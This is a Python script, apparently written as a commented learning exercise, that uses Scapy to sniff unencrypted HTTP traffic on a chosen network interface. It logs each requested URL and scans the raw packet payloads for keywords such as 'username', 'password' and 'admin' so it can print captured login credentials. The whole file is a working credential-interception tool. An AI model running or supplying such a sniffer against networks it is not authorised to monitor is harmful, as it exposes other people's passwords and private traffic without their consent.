import scapy.all as scapy
from scapy.layers.http import HTTPRequest

def sniff(interface):
   scapy.sniff(iface=interface, store=False, prn=process_packet, filter="tcp port 80") 
   #to sniff the packets on the specified interface, store=False to avoid storing the packets in memory,
   # prn to specify the function to be called for each packet, and filter to specify the filter for the 
   # packets (in this case, we are sniffing only HTTP packets)

def get_url(packet):
   host = packet[HTTPRequest].Host.decode(errors="ignore") 
   #use errors="ignore" to ignore the error of decoding the packet if it contains non-ASCII characters
   #to get the host of the HTTP request and decode it to convert it from bytes to string
   
   path = packet[HTTPRequest].Path.decode(errors="ignore") 
   #to get the path of the HTTP request and decode it to convert it from bytes to string
   
   return host + path #to get the URL of the HTTP request by combining the host and path of the request

#to get the login information from the packet
def get_login_information(packet):
   if packet.haslayer(scapy.Raw): #to check if the packet has a Raw layer, which contains the login information of the packet
         load =packet[scapy.Raw].load.decode(errors="ignore")
         
         #some websites send (Raw) data , but it's not always login data, so we need to check if the packet contains login data
         keywords = ["username", "user", "login", "password", "pass", "secret","admin"] #some keywords to check if the packet contains login data
         for k in keywords:
            if k in load.lower(): #to check if the keyword is in the load of the packet, and use lower() to ignore the case of the keyword
               return load

#to process the packet
def process_packet(packet):
   
   if packet.haslayer(HTTPRequest): #to check if the packet has an HTTPRequest layer, which contains the URL of the packet
      url = get_url(packet)
      print("[+] HTTP Request >> " + url)
      login_info =get_login_information(packet)
      if login_info:
         print("\n\n[+] Possible username/password: " + login_info, "\n\n")
      

try:
   interface= input("[?] Enter the interface to sniff on (Default: eth0): ") or "eth0"
   print("[+] Sniffer started... Press CTRL+C to stop.")      
   sniff(interface)
except KeyboardInterrupt:
   print("[-] Detected CTRL + C Exiting .....")